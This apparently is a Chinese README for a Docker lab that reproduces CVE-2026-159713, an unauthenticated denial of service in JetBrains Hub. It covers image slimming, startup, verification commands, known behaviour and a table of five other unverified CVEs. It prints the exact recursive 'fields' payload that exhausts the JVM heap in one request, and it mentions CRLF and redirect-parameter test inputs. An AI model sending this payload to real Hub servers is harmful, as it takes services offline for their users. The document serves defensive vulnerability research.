# JetBrains Hub 2026.2.52586 —— CVE-2026-159713 复现环境

最小复现镜像（`role=repro`）：官方 JetBrains Hub **2026.2.52586**（`< 2026.3.2121`，受 CVE-2026-159713
影响）应用 + 已初始化的 Hub 数据；底座与 JDK 经过瘦身重建（见下）。镜像一起动就是**普通 Hub 模式**
（不再是首次安装的 Configuration Wizard），`/hub/api/rest/...` REST API 直接可用。

漏洞：**REST API 递归字段展开 未认证 DoS**（CWE-770）。一次未认证的
`GET /hub/api/rest/users/me?fields=x(@p);@p:f0(@p),f1(@p),f2(@p),f3(@p),f4(@p)` 会在
`FieldNodeBuilder` 里按 `k^10` 指数展开字段树（只限制深度 10 层，没有节点总数上限），单请求把
Hub JVM（`-Xmx600m`）堆打爆（`java.lang.OutOfMemoryError: Java heap space`）并返回 HTTP 500。
详见 `REPORT-CVE-2026-159713.md`。

## 镜像与 tar

- 镜像：`jetbrains-hub:2026.2.52586-dos`（digest
  `sha256:02f45335ec6dcab56d861e88c6385e9aac1ba84f161028501008d762217f35b2`）
  - 本地按配置的镜像前缀（`config.json` 的 `image_prefix`，占位 `<image_prefix>`）约定构建；
    为避免敏感字面量进入交付件，交付件里统一写不带前缀的名字 `jetbrains-hub:2026.2.52586-dos`。
- 外部 tar：`/home/wsl/chat/docker_tar/jetbrains-hub_2026.2.52586-dos.tar`
  （在交付目录之外；`sha256`/字节数以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准）
- 校验与导入：

```bash
TAR=/home/wsl/chat/docker_tar/jetbrains-hub_2026.2.52586-dos.tar
sha256sum "$TAR"          # 与 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 比对
docker load -i "$TAR"
docker images | grep jetbrains-hub      # 应见 jetbrains-hub:2026.2.52586-dos
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（允许重建瘦身）
- before_bytes：1442732772（官方 `jetbrains/hub:2026.2.52586` + 初始化 conf/data 的单阶段镜像）
- after_bytes：587780723（多阶段重建后的最终镜像，约 **-59%**）
- methods：
  - `multi-stage-build`：`jetbrains/hub:2026.2.52586` 仅作源 stage，只拷运行所需文件
  - `slim-base`：底座由 `amazonlinux:2023` 换为 `debian:bookworm-slim`
  - `dropped-jdk-jmods-man-legal`：Corretto 21 JRE 只留 `bin/lib/conf/release`（去掉 jmods 83MB 等）
  - `dropped-wizard-webapp`：去掉仅 Configuration Wizard 使用的 `/opt/hub/internal/wizard_web`（70MB）
  - `dropped-original-caches-and-volumes`：不带原底座缓存/文档，也不再声明 VOLUME
- 瘦身后在**最终镜像（同一 digest）**上重跑了 `verify-image.sh` 与 `repro-verify.sh`（种子 CVE），
  `slimming.verified_digest` = 镜像 digest。

## 启动

```bash
# 只需本地回环访问：推荐随机本地端口（127.0.0.1::8080）
docker run -d --name jbhub-dos-159713 -p 127.0.0.1::8080 jetbrains-hub:2026.2.52586-dos
PORT=$(docker port jbhub-dos-159713 8080/tcp | head -1 | awk -F: '{print $NF}')
echo "$PORT"

# 或者固定宿主端口 / 用 -P（注意：-P 或 127.0.0.1::8080 每次重建/重启都可能换宿主端口，必须 docker port 现查）
# docker run -d --name jbhub-dos-159713 -p 127.0.0.1:18080:8080 jetbrains-hub:2026.2.52586-dos
```

- 就绪判据：`GET /hub/api/rest/users/me?fields=id,name` 返回 200 且 body 含 `"type":"user"`
  （约 20–60 秒；首次启动慢一点）。用 `docker logs jbhub-dos-159713` 可以看 Hub 启动进度。
- 无 root / 无特权需求：不需要 `--privileged`、`--cap-add`、`--device`、`--network host`。
- 容器内端口：`8080/tcp`（HTTP，无 TLS）。
- 已初始化的内置账号：**`admin` / `HubRepro2026!`**（仅本复现环境使用；第一次启动已完成 Wizard 初始化）。
  这个复现**不需要登录**，guest 身份即可触发。

## 一键验证

```bash
KIT=/home/wsl/yixuan_skills/vul/kit
cd /home/wsl/chat/jetbrains-hub_2026.2.52586_dos
PORT=$(docker port jbhub-dos-159713 8080/tcp | head -1 | awk -F: '{print $NF}')

# 1) 未认证基线：应 200，毫秒级，guest 用户 JSON
curl -s --noproxy '*' "http://127.0.0.1:$PORT/hub/api/rest/users/me?fields=id,name"; echo

# 2) 直接跑 PoC（不抓包）——末行应为 REPRO_VERDICT: PASS ...
REPRO_NONCE=RV-localcheck python3 poc/cve-2026-159713.py --target 127.0.0.1:$PORT

# 3) 完整抓包验证（自动起停 dumpcap、校验 PCAP 含本次 nonce、回写 MANIFEST）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-159713.py \
  --target 127.0.0.1:$PORT --cve CVE-2026-159713 \
  --capture-port $PORT --project . --update-manifest --force --timeout 240
```

PoC 行为：对照 A（`fields=id,name`，200 且毫秒级）→ 对照 B（k=1 自引用投影，200 且快速）→
k=2/3/4 记录耗时（指数放大）→ 触发 k=5（预期 HTTP 500 或超时，耗时数秒）→ 触发后再请求一次普通
fields 记录服务是否恢复 → 最后等 2 秒让抓包收全再退出。nonce 通过 `X-Repro-Nonce` 请求头带入，
PCAP 原始字节里可检索。

## 已知现象（不是坏了）

- **触发请求返回 HTTP 500 `Request failed.` 是预期结果**：Hub 堆被字段树打爆（JVM 抛
  `OutOfMemoryError: Java heap space`），Jetty 返回 500。`docker logs jbhub-dos-159713` 里能看到
  `java.lang.OutOfMemoryError: Java heap space` 与 400%+ CPU 的 GC 抖动。
- **每次触发 OOM 都会写一个 ~950MB 的 heap dump**：官方默认 `-XX:+HeapDumpOnOutOfMemoryError`，
  文件在容器内 `/opt/hub/logs/java_pid*.hprof`，容器可写层随之变大（`docker rm -f` 后消失）。
- **触发后 Hub 一般能自己恢复**（再请求 `fields=id,name` 通常 200、毫秒级），但重复触发会持续占 CPU/磁盘。
- **k=4 的耗时不稳定**（约 0.45–1.6s，取决于 JVM JIT/GC 状态，指数增长方向不变）；k=5 才会 OOM。
- **宿主端口会变**：用 `-p 127.0.0.1::8080`（或 `-P`）时，容器重建/重启后宿主机端口会重新分配，
  每次都要 `docker port` 现查。
- 交付镜像去掉了 Configuration Wizard 前端（`internal/wizard_web`）：实例已初始化，不会被 Wizard
  接管；如果你清空 `/opt/hub/conf`、`/opt/hub/data` 想重新初始化，Wizard 页面起不来（属镜像裁剪的已知差异）。
- 触发后 PCAP 里能看到的最后一条可能是 500 响应；PoC 末尾特意停 2 秒，避免 dumpcap 在 SIGINT 时
  丢掉最后几个还没被采集线程取走的包。

## 安全声明

- 这是**漏洞复现环境**：内置账号 `admin` / `HubRepro2026!` 口令很弱且写在文档里；
  **严禁暴露到公网或任何不可信网络**！只用 `-p 127.0.0.1:<port>:8080` 绑定本地回环，用完
  `docker rm -f jbhub-dos-159713`。
- 不要在生产或与他人共享的环境里运行这个镜像（它会 OOM，且 OOM 会写大 heap dump）。
- 镜像里不含任何真实凭据/密钥（只有初始化时的本地测试数据）。

## 边界（这个环境不展示什么）

- 只复现了 `GET /hub/api/rest/users/me` 端点的 `fields` 递归展开；其它 REST 端点（同一代码路径）
  没有逐个验证。
- 未做并发/持续攻击测试（只证明单请求 OOM + HTTP 500）。
- 未测 `fields` 语法的 `page`/`obsoletePage` 等其它子语法。
- 修复版本对照（`jetbrains/hub:2026.3.2121`：同样 payload 返回 400、无 OOM）是在另一个官方镜像上做的，
  不是这份交付镜像；详见 `REPORT-CVE-2026-159713.md` §5.3。
- 未测官方其它版本区间（2026.3.2121 之前/之后的具体小版本）。
- 本轮还做了 NVD / CVE.org 关键词扩展：默认关键词 `hub`（来自种子 CPE product）命中 800 条但
  0 条满足“同产品 + AV:N + 版本匹配”；改用更精确的 `--keyword "JetBrains Hub"` 后选出 5 条候选，
  全部在**本镜像**上逐一尝试，结论都是 `UNVERIFIED`（默认初始化实例缺少各候选的前置条件——
  没有 Google Workspace 认证模块/组同步、没有已注册 OAuth 应用与审批流、没有受信服务永久令牌、
  没有低权限管理用户），详见 `docs/CVE-2026-159713-nvd-candidates.md` 与各 `REPORT-CVE-<id>.md`。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-159713 | PASS | 70 | evidence/CVE-2026-159713.pcap | poc/cve-2026-159713.py | REPORT-CVE-2026-159713.md | 未认证 GET /hub/api/rest/users/me?fields=x(@p);@p:f0(@p),...,f4(@p) -> HTTP 500 4.3s（Hub JVM 堆耗尽，日志 OutOfMemoryError: Java heap space）; k=4 -> HTTP 200 0.45s，基线 fields=id,name 0.009s；k=1 对照 0.007s；endpoint=http://127.0.0.1:32779/hub/api/rest/users/me |
| CVE-2026-159714 | UNVERIFIED | - | - | poc/cve-2026-159714.py | REPORT-CVE-2026-159714.md | 前置条件不存在：实例只配置了内置 Hub 认证模块（CoreauthmoduleJSON，无 Google Workspace/ExternalOAuth2 认证模块），用户组只有内置组（'{"type":"UsergroupsPage","skip":0,"top":100,"total":2,"usergroups":[{"type":"userGroup","id":"ec6a5fcf-c6cf-4c01-b6e0-87'），无法构造 Google Workspace 组名同步导致的权限提升（authmodules HTTP 200，usergroups HTTP 200）；镜像为默认初始化配置，未接外部 IdP |
| CVE-2026-151789 | UNVERIFIED | - | - | poc/cve-2026-151789.py | REPORT-CVE-2026-151789.md | 未能建立/观察到 OAuth pending redirect URI 夹带：默认实例只有内置 OAuth service（无已注册回调 URI 的应用），未认证 /hub/api/rest/oauth2/auth 直接 303 到 /hub/auth/oauth/error?message_token=... （HTTP 303，Location='http://127.0.0.1:32779/hub/auth/oauth/error?message_token=VpIwdQTN2141oQfByQl6Lb8vp&client'），重复 redirect_uri 参数（参数污染）同样只到错误页（HTTP 303），没有进入“管理员审批 pending redirect URI”流程 |
| CVE-2026-151787 | UNVERIFIED | - | - | poc/cve-2026-151787.py | REPORT-CVE-2026-151787.md | 未复现 OAuth 登录 CRLF 注入/审计日志伪造：/hub/api/rest/oauth2/auth 携带 %0d%0a 载荷的 3 次请求均只返回 HTTP [303, 303, 303]（303 -> /hub/auth/oauth/error），响应头/体无 CRLF 注入迹象，管理员审计事件 total 38->38 无伪造记录（也无注入标记）；默认实例只有内置 Hub OAuth service，没有可走的 OAuth 登录/应用流程 |
| CVE-2026-151790 | UNVERIFIED | - | - | poc/cve-2026-151790.py | REPORT-CVE-2026-151790.md | 前置条件不存在：默认实例里 trusted=true 的服务数为 0，用户只有 2 个（admin/guest），用户永久令牌总数为 0；没有受信服务的永久令牌，也没有只有 Manage Service 权限的非管理员用户，无法构造“Manage Service 权限借受信服务永久令牌提权为管理员”的链路 |
| CVE-2026-151791 | UNVERIFIED | - | - | poc/cve-2026-151791.py | REPORT-CVE-2026-151791.md | 前置条件不存在：默认实例只有 2 个用户（admin/guest），永久令牌总数 0（被禁用的 0），没有“有服务/用户管理权限但不是管理员”的普通用户，也没有被禁用的、属于更高级服务/用户的永久令牌，无法构造“重新启用被禁用永久令牌”的越权场景 |

总计 6 条：PASS=1 FAIL=0 UNVERIFIED=5
<!-- STATUS:END -->
